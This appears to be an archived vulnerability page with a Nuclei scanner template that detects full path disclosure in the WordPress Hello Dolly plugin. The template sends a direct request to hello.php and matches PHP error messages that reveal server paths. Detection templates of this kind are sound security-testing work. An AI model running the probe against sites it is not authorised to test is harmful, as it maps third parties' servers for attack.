---
title: 'wp-hello-dolly-fpd: WordPress Plugin Hello Dolly - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-hello-dolly-fpd.yaml
biupoc_url: https://poc.biu.life/ti/73EFDtQJI6pF3uuJdzsaIsqPHB4QFSgRlon5kWBxkrTCo9JLLJ5-WgPSl6w370RrWEcSg19GsHboj0SmoQQMepwOZoNI4w3RoOG5eskfSt5qTuzJdOnE55ltWA
references:
- https://blog.segu-info.com.ar/2009/09/vulnerabilidad-en-la-mayoria-de-los.html
- https://blog.zerial.org/seguridad/vulnerabilidad-en-la-mayoria-de-los-plugins-para-wordpress/
- https://wordpress.org/plugins/hello-dolly/
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://patchstack.com/database/wordpress/plugin/squeeze/vulnerability/wordpress-squeeze-plugin-1-6-full-path-disclosure-fpd-vulnerability
- https://www.pluginvulnerabilities.com/2023/10/09/full-path-disclosure-vulnerability-in-simple-file-list/
- https://beaglesecurity.com/blog/vulnerability/fpd-vulnerability.html
- https://github.com/WordPress/hello-dolly
- https://wpscan.com/vulnerability/5a7c6367-a3e6-4411-8865-2a9dbc9f1450/
---

# wp-hello-dolly-fpd: WordPress Plugin Hello Dolly - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/73EFDtQJI6pF3uuJdzsaIsqPHB4QFSgRlon5kWBxkrTCo9JLLJ5-WgPSl6w370RrWEcSg19GsHboj0SmoQQMepwOZoNI4w3RoOG5eskfSt5qTuzJdOnE55ltWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin Hello Dolly plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-hello-dolly-fpd

info:
  name: WordPress Plugin Hello Dolly - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Hello Dolly plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/hello-dolly/
  metadata:
    max-request: 1
    verified: false
    publicwww-query: "/plugins/hello-dolly/"
  tags: debug,wordpress,fpd,vuln,hello-dolly,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/hello-dolly/hello.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "hello-dolly")'
          - 'contains_any(body, "Fatal error", "Uncaught Error","Call to undefined") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 490a004630440220681b8d9a1ebfcfa4e0364eac94fbace8a2dd059ee89607b4061ebf852bff1af302207314386ce4d093a569b434b37c0c8cbb82b811aea9ec09ef59b13e546d8ec649:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-hello-dolly-fpd-wordpress-plugin-hello-dolly-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-hello-dolly-fpd-wordpress-plugin-hello-dolly-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-hello-dolly-fpd.yaml
- https://blog.segu-info.com.ar/2009/09/vulnerabilidad-en-la-mayoria-de-los.html
- https://blog.zerial.org/seguridad/vulnerabilidad-en-la-mayoria-de-los-plugins-para-wordpress/
- https://wordpress.org/plugins/hello-dolly/
- https://owasp.org/www-community/attacks/Full_Path_Disclosure
- https://patchstack.com/database/wordpress/plugin/squeeze/vulnerability/wordpress-squeeze-plugin-1-6-full-path-disclosure-fpd-vulnerability
- https://www.pluginvulnerabilities.com/2023/10/09/full-path-disclosure-vulnerability-in-simple-file-list/
- https://beaglesecurity.com/blog/vulnerability/fpd-vulnerability.html
- https://github.com/WordPress/hello-dolly
- https://wpscan.com/vulnerability/5a7c6367-a3e6-4411-8865-2a9dbc9f1450/
